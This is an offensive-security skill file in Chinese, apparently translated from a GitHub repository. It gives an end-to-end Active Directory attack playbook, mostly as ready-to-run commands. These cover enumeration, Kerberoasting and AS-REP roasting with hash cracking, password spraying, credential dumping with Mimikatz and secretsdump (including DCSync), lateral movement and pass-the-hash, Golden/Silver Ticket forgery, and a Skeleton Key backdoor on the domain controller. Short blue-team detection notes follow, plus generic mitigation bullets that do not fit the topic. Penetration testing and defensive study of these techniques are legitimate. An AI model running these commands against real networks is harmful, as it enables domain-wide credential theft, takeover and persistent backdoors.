---
name: active-directory-full-attack-chain
title: Active Directory — 完整攻击链
description: 执行一次完整的 Active Directory 渗透测试，从初始枚举直到域控统治。将本技能用于 AD 安全评估，包括 LDAP 枚举、Kerberos 攻击（Kerberoasting、AS-REP roasting）、BloodHound 攻击路径分析、使用 Mimikatz 进行凭据转储、通过 PsExec/WMI/DCOM 横向移动、用于导出 NTDS 的 DCSync，以及 Golden/Silver Ticket 伪造。覆盖从域用户到域管理员的完整杀伤链。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [active-directory, kerberos, bloodhound, mimikatz, dcsync, golden-ticket, lateral-movement, domain-admin, pentest]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-full-attack-chain/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory — 完整攻击链

## 使用场景
- 当对 Windows/AD 环境开展内网渗透测试时
- 当你拥有域用户凭据并需要提升到域管理员时
- 在针对企业 Active Directory 基础设施的红队行动期间
- 当评估 AD 安全态势与攻击路径时

## 前置条件
- 域用户凭据（最低要求）
- 位于同一网络的 Kali Linux 或 Windows 攻击机
- Impacket 工具集（`pip install impacket`）
- 用于攻击路径可视化的 BloodHound + Neo4j
- 用于横向移动的 CrackMapExec / NetExec
- 用于凭据攻击的 Mimikatz 或 Rubeus

## 工作流程

### 阶段 1：域枚举

```bash
# 使用域用户凭据枚举域信息
# LDAP 枚举
ldapdomaindump -u 'DOMAIN\user' -p 'Password123' dc.domain.local -o ldap_dump/

# 通过 CrackMapExec 获取域信息
crackmapexec smb dc.domain.local -u user -p 'Password123' --pass-pol
crackmapexec smb 10.10.10.0/24 -u user -p 'Password123' --shares

# 枚举用户
crackmapexec smb dc.domain.local -u user -p 'Password123' --users
# 枚举组
crackmapexec smb dc.domain.local -u user -p 'Password123' --groups

# 使用 Impacket
GetADUsers.py -all domain.local/user:Password123 -dc-ip 10.10.10.1

# PowerView（若在 Windows 上）
Import-Module .\PowerView.ps1
Get-DomainUser -Properties samaccountname,description | fl
Get-DomainGroup -AdminCount | Select-Object name
Get-DomainComputer -Properties name,operatingsystem | fl
Find-LocalAdminAccess
```

### 阶段 2：BloodHound — 攻击路径发现

```bash
# 使用 SharpHound 收集 AD 数据
# 从 Windows：
.\SharpHound.exe -c All -d domain.local

# 从 Linux（bloodhound-python）：
bloodhound-python -u user -p 'Password123' -d domain.local -dc dc.domain.local -c All

# 启动 Neo4j 与 BloodHound
sudo neo4j start
bloodhound --no-sandbox

# 将 .zip 数据导入 BloodHound
# 要运行的关键查询：
# - "Find Shortest Paths to Domain Admin"
# - "Find All Kerberoastable Accounts"
# - "Find Principals with DCSync Rights"
# - "Find Computers where Domain Users are Local Admin"
# - "Shortest Paths from Owned Principals"
```

### 阶段 3：Kerberos 攻击

```bash
# AS-REP Roasting（无需预认证）
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip 10.10.10.1 -format hashcat -outputfile asrep.hash

# 破解 AS-REP 哈希
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt

# Kerberoasting（为 SPN 请求服务票据）
GetUserSPNs.py domain.local/user:Password123 -dc-ip 10.10.10.1 -outputfile kerberoast.hash

# 破解 Kerberos TGS 哈希
hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt

# 使用 Rubeus（Windows）
.\Rubeus.exe kerberoast /outfile:kerberoast.hash
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.hash

# Kerbrute — 用户名枚举 + 密码喷洒
kerbrute userenum --dc dc.domain.local -d domain.local users.txt
kerbrute passwordspray --dc dc.domain.local -d domain.local users.txt 'Password123'
```

### 阶段 4：凭据转储

```bash
# 通过 secretsdump 远程转储 NTDS（若你拥有管理员凭据）
secretsdump.py domain.local/admin:AdminPass@dc.domain.local

# DCSync 攻击（需要复制权限）
secretsdump.py -just-dc domain.local/user:Password123@dc.domain.local

# Mimikatz（在已攻陷的 Windows 机器上）
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords     # 从内存中转储明文密码
sekurlsa::tickets             # 转储 Kerberos 票据
lsadump::dcsync /domain:domain.local /user:Administrator  # DCSync

# LSASS 转储（远程）
crackmapexec smb target -u admin -p 'AdminPass' -M lsassy

# SAM/SYSTEM 转储
crackmapexec smb target -u admin -p 'AdminPass' --sam

# DPAPI 凭据提取
secretsdump.py -just-dc-user krbtgt domain.local/admin:AdminPass@dc.domain.local
```

### 阶段 5：横向移动

```bash
# PsExec（ADMIN$ 共享）
psexec.py domain.local/admin:AdminPass@target.domain.local

# WMI Exec
wmiexec.py domain.local/admin:AdminPass@target.domain.local

# SMB Exec
smbexec.py domain.local/admin:AdminPass@target.domain.local

# DCOM Exec
dcomexec.py domain.local/admin:AdminPass@target.domain.local

# Evil-WinRM
evil-winrm -i target.domain.local -u admin -p 'AdminPass'

# Pass-the-Hash（使用 NTLM 哈希代替密码）
psexec.py domain.local/admin@target -hashes :NTLM_HASH_HERE

# CrackMapExec 批量横向移动
crackmapexec smb 10.10.10.0/24 -u admin -p 'AdminPass' -x 'whoami' --exec-method smbexec

# Over-Pass-the-Hash（将 NTLM 转换为 Kerberos TGT）
getTGT.py domain.local/admin -hashes :NTLM_HASH -dc-ip dc.domain.local
export KRB5CCNAME=admin.ccache
psexec.py domain.local/admin@dc.domain.local -k -no-pass
```

### 阶段 6：域控统治

```bash
# Golden Ticket（需要 krbtgt 的 NTLM 哈希）
# 获取域 SID
lookupsid.py domain.local/admin:AdminPass@dc.domain.local

# 伪造 Golden Ticket
ticketer.py -nthash KRBTGT_NTLM_HASH -domain-sid S-1-5-21-XXXX -domain domain.local Administrator
export KRB5CCNAME=Administrator.ccache
psexec.py domain.local/Administrator@dc.domain.local -k -no-pass

# Silver Ticket（针对特定服务）
ticketer.py -nthash SERVICE_NTLM_HASH -domain-sid S-1-5-21-XXXX \
  -domain domain.local -spn cifs/target.domain.local Administrator

# Skeleton Key（后门域控的 LSASS）
mimikatz.exe "privilege::debug" "misc::skeleton"
# 现在 ANY（任何）用户都可以用密码 "mimikatz" 通过认证

# AdminSDHolder 持久化
# 修改 AdminSDHolder ACL，为你自己授予持久的 admin 访问权限

# 域信任利用
Get-DomainTrust
Get-ForestDomain
# 通过 SID history 注入跨越信任边界发起攻击
```

## 🔵 蓝队检测
- **SIEM 告警**：监控 DCSync（事件 ID 4662，含复制 GUID）、Golden Ticket（事件 ID 4769，TGT 生命周期异常）、Kerberoasting（事件 ID 4769，使用 RC4 加密）
- **蜜罐账户**：创建带有 SPN 的虚假服务账户，并对认证尝试告警
- **LAPS**：部署本地管理员密码解决方案（Local Administrator Password Solution）以防止横向移动
- **特权访问工作站**：隔离管理员凭据
- **分层管理员模型**：分离域管理员、服务器管理员、工作站管理员

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Kerberoasting | 为服务账户请求 TGS 票据并离线破解 |
| AS-REP Roasting | 攻击未启用 Kerberos 预认证的账户 |
| DCSync | 模拟域控复制以提取 NTDS 凭据 |
| Golden Ticket | 使用 krbtgt 哈希伪造的 TGT——无限的域访问权限 |
| Silver Ticket | 为特定服务伪造的 TGS——定向访问 |
| Pass-the-Hash | 直接使用 NTLM 哈希进行认证，无需密码 |
| BloodHound | 基于图的 AD 攻击路径可视化工具 |

## 输出格式
```
Active Directory 渗透测试报告
================================
域：CORP.DOMAIN.LOCAL
域控制器：DC01、DC02
林功能级别：Windows Server 2016

攻击路径摘要：
  初始访问：域用户（jsmith），通过密码喷洒
  → 对 svc_sql 执行 Kerberoasting（2 分钟内破解）
  → svc_sql 是 SQL01 上的本地管理员
  → 在 SQL01 上转储凭据 → 获得域管理员哈希
  → DCSync → 完整导出 NTDS.dit
  → 4,532 个用户账户被攻陷

严重发现：
1. 可 Kerberoast 且使用弱密码的服务账户（svc_sql: Summer2024!）
2. 47 个用户勾选了"不需要 Kerberos 预认证"（可 AS-REP roast）
3. Domain Users 组在 12 台服务器上拥有本地管理员权限
4. 未部署 LAPS——所有工作站使用相同的本地管理员密码
5. krbtgt 密码上次更改时间：2019 年（Golden Ticket 风险）
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化，并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- MITRE ATT&CK：[Kerberos Attacks](https://attack.mitre.org/techniques/T1558/)
- HackTricks：[Active Directory Methodology](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- Impacket：[Tool Documentation](https://github.com/fortra/impacket)
- BloodHound：[Official Wiki](https://bloodhound.readthedocs.io/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/active-directory-full-attack-chain/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
